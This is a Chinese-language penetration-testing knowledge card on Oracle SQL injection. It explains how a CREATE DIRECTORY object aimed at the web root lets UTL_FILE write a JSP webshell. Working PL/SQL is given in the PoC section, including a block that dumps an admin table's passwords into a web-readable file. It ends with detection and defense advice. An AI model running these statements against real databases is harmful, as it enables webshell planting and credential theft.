---
id: web-generic-sqli-oracle-utl-file-write-webroot-webshell
title: Oracle 注入后 UTL_FILE 写文件：CREATE DIRECTORY 指向 Web 目录，utl_file.fopen/put_line 写 JSP 拿 WebShell 或按行导出查询数据
type: scenario
domain: web
path: web/generic/sqli
technique: oracle-utl-file-write-webroot-webshell
tags:
- sqli
- oracle
- utl-file
- file-write
- webshell
- sql-injection
- create-directory
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1532
  verified_at: '2026-12-22T13:55:50+08:00'
  notes: 已对照原文文字核对：CREATE DIRECTORY 指向 Web 目录、utl_file.fopen 加 put_line 加 fclose 写文件、directory 名在 fopen 中须大写、需 CREATE DIRECTORY 权限、for 循环 put_line 按行导出 select 结果、低权限表空间数据文件写 Web 目录（原文自述未确认写入内容）均与原文一致；原文 GetShell 示例仅写入 hello world.，未给完整 JSP webshell，卡内已注明；外链图未下载（截图未本地化），卡未依赖图内独有细节；affected_versions 原文未标注，不设置。
url: /docs/web/generic/sqli/web-generic-sqli-oracle-utl-file-write-webroot-webshell/
draft: false
kb_aliases:
- Oracle UTL_FILE getshell
- utl_file.fopen 写 webshell
- CREATE DIRECTORY 指向 Web 目录
- Oracle 写文件 getshell
- utl_file.put_line 导出数据
- Oracle SQL 注入 文件写入
---

## 一句话结论

拿到 Oracle 注入或 SQL 执行后，若当前账号具备 CREATE DIRECTORY 权限且数据库进程对 Web 目录可写，可先 `create or replace directory <名> as '<webroot>'` 把 Oracle 目录对象指向站点根目录，再在 PL/SQL 块里用 `utl_file.fopen('<DIR>','x.jsp','w')` + `utl_file.put_line` 把 JSP 代码写入 Web 目录得到 WebShell；同一套 utl_file 写法还能把 `select` 结果按行拼成文件（数据导出/备份）。

## 原理

- **UTL_FILE 是 Oracle 内置 PL/SQL 文件读写包**：在数据库进程（Oracle 软件安装用户）权限下读写数据库服务器本地文件，路径必须通过“目录对象”引用。
- **目录对象**：`create [or replace] directory <dir_name> as '<os_path>'` 为 OS 路径起别名；`utl_file.fopen` 的第一个参数是目录对象名而不是路径。原文强调 **directory 名在 fopen 里必须大写**（`GETSHELL_DIR`/`CUX_LOG_DIR`）。
- **写文件三步**：`frw := utl_file.fopen('GETSHELL_DIR','yzmm.jsp','w')`（'w' 覆盖写）→ `utl_file.put_line(frw,'<内容>')`（可循环多行）→ `utl_file.fclose(frw)`。
- **前置权限**：原文写明“用户必须的具有创建 DIRECTORY 的权限”；此外数据库 OS 用户必须对目标 Web 目录有写权限（常见于 DB 与 Web 同机部署或共享目录），且需要知道 Web 绝对路径。
- **数据导出**：用 `for rec in (select ...) loop` 逐行 `put_line(frw, rec.id||','||rec.password)`，把查询结果写成 Web 目录下可 HTTP 访问的 txt，绕过回显限制。
- **原文 GetShell 示例只写了 `hello world.` 到 `yzmm.jsp` 作演示**（截图未本地化）；真正利用时把 put_line 内容换成 JSP/脚本代码（如执行命令的 JSP）即可。
- **入口限制**：`create directory` 是 DDL，单条 `select` 的注入点无法直接执行，需要可堆叠执行、sql-shell、数据库账号或 PL/SQL 执行入口。

## 触发条件

- Oracle 注入可执行任意 SQL/PLSQL（sql-shell、堆叠注入，或已拿到数据库账号凭据）。
- 当前账号具备 `CREATE ANY DIRECTORY`/`CREATE DIRECTORY` 权限（或 DBA）。
- 数据库主机可写 Web 目录（DB 与 Web 同机/共享文件系统），且知道 Web 绝对路径。
- `utl_file` 包执行权限未被回收，目录对象名在 fopen 中以大写引用。

## 利用步骤

1. 确认当前 Oracle 账号能否 `create or replace directory`（无权限则转向 Java Source/外部库等路线）。
2. 获取 Web 根路径（已知部署路径、报错信息或历史泄露）。
3. 创建指向 Web 目录的目录对象：`create or replace directory getshell_dir as '<webroot>';`。
4. 在 PL/SQL 块中 fopen → put_line（写入 JSP 代码）→ fclose。
5. 访问写入的 JSP 验证执行结果；如需外带数据，改用 for 循环逐行 put_line 把查询结果写到 Web 目录下的文本文件再下载。

## PoC

原文的写文件（GetShell 演示）SQL：

```sql
create or replace directory getshell_dir as 'E:/soft/apache-tomcat-7.0.37/webapps/SqlInjection/';

declare
    frw   utl_file.file_type;
    begin
        frw:=utl_file.fopen('GETSHELL_DIR','yzmm.jsp','w');
        utl_file.put_line(frw,'hello world.');
        utl_file.fclose(frw);
    end;
/
```

原文的数据导出 SQL（逐行写 admin 表到 webroot 下 txt）：

```sql
create or replace directory cux_log_dir as 'E:/soft/apache-tomcat-7.0.37/webapps/ROOT/selina';

declare
    frw   utl_file.file_type;
    begin
        frw:=utl_file.fopen('CUX_LOG_DIR','emp.txt','w');
        for rec in (select * from admin) loop
            utl_file.put_line(frw,rec.id||','||rec.password);
        end loop;
        utl_file.fclose(frw);
    end;
/
```

说明：原文仅写入 `hello world.` 验证写文件，未给出完整 JSP WebShell 内容（截图未本地化）；把 put_line 内容替换为 JSP 代码即同一写法。

## 变体与关联

- 同源外带：[[web-generic-sqli-oracle-utl-http-httpuritype-oob]]（utl_http.request / HTTPURITYPE 把数据拼进 URL 外带，以及 utl_inaddr DNSLog 通道）。
- 高权限 RCE 路线：[[web-generic-sqli-oracle-java-source-dbms-jvm-exp-perms-command-exec]]（Java Source 命令执行）、[[web-generic-sqli-oracle-create-library-external-so-command-exec]]（外部库）、[[web-generic-sqli-oracle-dbms-xmlquery-java-source-command-exec]]。
- 注入取数基础：[[web-generic-sqli-oracle-union-type-sensitive-dual-enumeration]]、[[pentest-recon-oracle-injection-version-user-privilege-enumeration]]。
- 变体：无 CREATE DIRECTORY 权限时原文另提“表空间数据文件写入 Web 目录”的低权限思路（原文自述未确认写入内容，不展开）。
- 边界：目录对象名未大写、utl_file 权限被回收、数据库 OS 用户对 Web 目录无写权限、DB 与 Web 分离且无共享目录时失效。

## 检测与防御

- 检测：审计 `CREATE [OR REPLACE] DIRECTORY` DDL、`UTL_FILE.FOPEN`/`PUT_LINE` 调用；`ALL_DIRECTORIES` 中出现指向 Web 根目录的目录对象；Oracle 进程在 Web 目录下新建 `.jsp`/`.txt` 文件。
- 防御：业务账号最小权限，回收 `CREATE ANY DIRECTORY` 与 `UTL_FILE` 执行权限；数据库与 Web 分离部署、OS 权限隔离，Web 目录禁止数据库 OS 用户写入；启用数据库审计与文件完整性监控。
